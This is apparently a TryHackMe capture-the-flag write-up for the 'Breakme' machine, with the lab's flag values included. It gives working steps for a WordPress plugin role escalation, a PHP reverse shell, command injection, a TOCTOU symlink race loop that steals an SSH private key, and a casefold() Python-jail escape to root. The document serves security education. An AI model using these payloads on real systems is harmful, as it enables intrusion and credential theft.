---
tags:
  - CTF
  - TryHackMe
  - writeup
  - command-injection
  - ghidra
  - linux
  - privilege-escalation-plugin
  - python-jail
  - race-condition
  - reverse-engineering
  - suid
  - toctou
  - wordpress
  - web
  - re
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  root: e257d58481412f8772e9fb9fd47d8ca4
---

# Breakme — TryHackMe

## Summary
A WordPress installation with a vulnerable plugin (WP Data Access) enabling privilege escalation from subscriber to admin. Admin → PHP shell via theme editor. Internal web app on port 9999 has command injection → shell as `john`. SUID `readfile` binary owned by `youcef` is vulnerable to TOCTOU race condition → steal youcef's SSH key → second flag. `youcef` can run `/root/jail.py` as root — escape the Python jail using `casefold()` bypass → root.

---

## Flags

| Flag | Value |
|---|---|
| First flag (john) | `5c3ea0d312568c7ac68d213785b26677` |
| Second flag (youcef) | `df5b1b7f4f74a416ae27673b22633c1b` |
| Root flag | `e257d58481412f8772e9fb9fd47d8ca4` |

---

## Enumeration
```bash
echo "<IP> breakme.thm" >> /etc/hosts

nmap -sVC -p- --min-rate 5000 <IP>
# 22/SSH, 80/HTTP (Apache default page)

# Directory fuzzing
ffuf -u http://breakme.thm/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
# /wordpress

wpscan --url http://breakme.thm/wordpress/ -e u,p,t
# Plugin found: WP Data Access (vulnerable version)
# Users enumerated: admin (or similar)
```

---

## Step 1 — WordPress Plugin Privesc → Admin

**CVE:** WP Data Access plugin vulnerability — allows subscriber to escalate to admin by adding `wpda_role[]=administrator` to a profile update request.

```bash
# Register as a subscriber user
# Log in, go to profile update
# Intercept POST in Burp Suite
# Add to POST body:
wpda_role[]=administrator

# Submit → role is now administrator
```

> [!tip] WP Data Access Plugin Privesc
> Adding `wpda_role[]=administrator` to a profile update POST body escalates any subscriber to admin. This is a classic OWASP A01 (Broken Access Control) -- always test role parameters in CMS profile update requests.

Log in as admin → **Appearance → Theme File Editor → 404 Template** → replace with PHP reverse shell → save.

```bash
nc -lvnp 4444
curl http://breakme.thm/wordpress/wp-content/themes/twentytwentyone/404.php
# Shell as www-data
```

---

## Step 2 — Command Injection in Internal App → john

```bash
# Enumerate from www-data shell
netstat -tlnp
# Port 9999 running locally as john

# Read wp-config.php for DB creds
cat /var/www/html/wordpress/wp-config.php

# Access internal app via curl or set up SSH tunnel
# The app has a user input field — test for injection
# Filtering: most special chars blocked, but | works

# Test: | id
# Confirm RCE

# Inject reverse shell — use ${IFS} for spaces, | for pipe
# Payload: |/dev/shm/rev.sh||
# (upload rev.sh to /dev/shm first via www-data)
```

```bash
# Shell as john → first flag
cat /home/john/user.txt
# 5c3ea0d312568c7ac68d213785b26677
```

---

## Step 3 — TOCTOU Race Condition: readfile SUID → youcef SSH key

In `/home/youcef/`, there's a SUID binary called `readfile` owned by youcef. As john (UID 1002), we can run it.

**Binary analysis (Ghidra):**
1. Checks `argc == 2` (one filename argument)
2. Checks file exists (`access()`)
3. Checks caller UID == 1002 (john) ✓
4. Checks filename doesn't contain `flag` or `id_rsa`
5. Checks file is **not** a symlink (`lstat()`)
6. `usleep()` — introduces a delay
7. Opens and reads the file

> [!important] TOCTOU Race Condition Timing
> The `usleep()` between `lstat()` (check) and `open()` (use) creates the exploitable window. Both loops must run simultaneously -- one toggling the file type, the other invoking the binary. It may take many iterations to win the race.

**TOCTOU:** The check (is it a symlink?) and the use (open and read) are separated by `usleep`. During that window, swap the file from a regular file to a symlink pointing to youcef's SSH key.

```bash
# Loop 1 — constantly toggle between regular file and symlink
while true; do
    ln -sf /home/youcef/.ssh/id_rsa /tmp/file
    rm /tmp/file
    touch /tmp/file
done &

# Loop 2 — constantly run readfile hoping to win the race
while true; do
    /home/youcef/readfile /tmp/file 2>/dev/null
done
```

When the race is won, `readfile` prints youcef's SSH private key. Copy it and SSH in.

```bash
# Crack SSH key passphrase if needed
ssh2john youcef_key > key.hash
john key.hash --wordlist=/usr/share/wordlists/rockyou.txt

ssh -i youcef_key youcef@breakme.thm
cat ~/user.txt
# df5b1b7f4f74a416ae27673b22633c1b
```

---

## Step 4 — Python Jail Escape → Root

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/python3 /root/jail.py

sudo /usr/bin/python3 /root/jail.py
# Welcome to Python jail
# Will you stay locked forever
# Or will you BreakMe
# >>
```

**Filtered keywords include:** `import`, `os`, `system`, `subprocess`, `lower`, etc.

> [!note] casefold() Bypass for Python Jails
> `casefold()` is a Unicode-aware lowercase function that is rarely blacklisted. Using `'__IMPORT__'.casefold()` resolves to `__import__` without the literal string ever appearing in the input, defeating naive keyword filters.

**Bypass using `casefold()` (equivalent to `lower()` but not blocked):**

```python
# jail.py evaluates input via exec() — valid Python executes

# Payload — import os and call system using casefold to bypass filter:
print(__builtins__.__dict__['__IMPORT__'.casefold()]('OS'.casefold()).__dict__['SYSTEM'.casefold()]('/bin/bash'))
```

Or the alternative that works for some filter configurations:

```python
print(__builtins__.__dict__['__IMPORT__'.casefold()]('OS'.casefold()).__dict__[f'SYSTEM'.casefold()]('BASH'.casefold()))
```

```bash
# Root shell drops
whoami
# root

cat /root/.root.txt
# e257d58481412f8772e9fb9fd47d8ca4
```

---

## Attack Chain Summary

```
WordPress /wordpress/ → WPScan → subscriber account
  → WP Data Access plugin privesc: wpda_role[]=administrator in profile update
  → Admin → Theme Editor 404.php → PHP shell → www-data

  → Port 9999 internal app as john → command injection via | character
  → /dev/shm/rev.sh shell → john → first flag

  → /home/youcef/readfile (SUID, UID 1002 required)
  → Binary analysis in Ghidra → TOCTOU race condition
  → Two-loop race: toggle /tmp/file between regular ↔ symlink → id_rsa
  → Copy key, crack passphrase → SSH as youcef → second flag

  → sudo /usr/bin/python3 /root/jail.py
  → Python jail: exec() with keyword filters
  → casefold() bypass: __builtins__.__dict__['__IMPORT__'.casefold()](...)
  → /bin/bash as root → root flag
```

---

## Key Concepts

**WP Data Access privilege escalation**
The plugin accepted `wpda_role[]` as a user-controlled parameter during profile updates. Since WordPress uses this array to assign roles, any authenticated subscriber could escalate to administrator immediately by injecting the value. A fundamental input validation failure.

**TOCTOU (Time of Check to Time of Use)**
A class of race condition vulnerability where a resource is checked (is this file a regular file?) and then used (open and read it) with a time gap between the two operations. If the resource can be changed in that gap, the check result is stale. The `readfile` binary's `usleep()` created an exploitable window. The attack: rapidly alternate the path between a regular file and a symlink, hoping the check sees a regular file but the read follows the symlink.

**Python jail escape via `casefold()`**
Python jails typically filter dangerous keywords using string matching or `blacklist`. `casefold()` (Unicode case folding, stricter than `lower()`) converts strings to lowercase without itself being a common filter target. By storing `'__IMPORT__'.casefold()` and `'OS'.casefold()`, the string `import` and `os` never appear literally in the input — bypassing naive string-based filters while still resolving to the correct function names via `__builtins__.__dict__`.

---

## Tools

| Tool | Purpose |
|---|---|
| `wpscan` | WordPress user/plugin enumeration |
| Burp Suite | Intercept profile update for privilege escalation |
| Ghidra | Reverse engineer `readfile` SUID binary |
| TOCTOU race script (bash loops) | Win race condition window |
| `ssh2john` + `john` | Crack SSH key passphrase |
| Python jail payload | `casefold()` filter bypass |

---

## Lessons Learned

1. **WordPress plugin vulnerabilities are rampant.** WP Data Access allowing arbitrary role assignment via profile update is a classic OWASP A01 (Broken Access Control). Any CMS plugin accepting role/permission arrays from client input without server-side validation is a privesc waiting to happen.

2. **Custom SUID binaries deserve code review.** A `usleep()` in a security-critical check-then-act sequence is a textbook TOCTOU vulnerability. Any time you see a delay between checking a file's properties and using it, assume a race condition is exploitable.

3. **Python jail filters based on string matching are brittle.** `casefold()`, string splitting, `chr()` + concatenation, and `getattr()` all bypass naive keyword blacklists. The only safe sandbox is a proper isolated execution environment, not regex over user input.

> [!warning] Don't Forget Internal Services
> Port 9999 was invisible from outside but pivotable from `www-data`. Always run `netstat -tlnp` or `ss -tlnp` after gaining a shell to find locally-bound services.

4. **Internal services on non-standard ports are attack surface.** Port 9999 running as `john` was invisible from the outside but pivotable from `www-data`. Always enumerate listening services after gaining a shell — `netstat -tlnp` or `ss -tlnp`.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `ffuf` | Directory / parameter fuzzing |
| `wpscan` | WordPress enumeration |
| `Burp Suite` | HTTP proxy / request manipulation |
| `john` | Password hash cracking |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `Ghidra` | Binary reverse engineering |
| `ssh` | Remote shell access |

---

*TryHackMe — Breakme | Pwned*
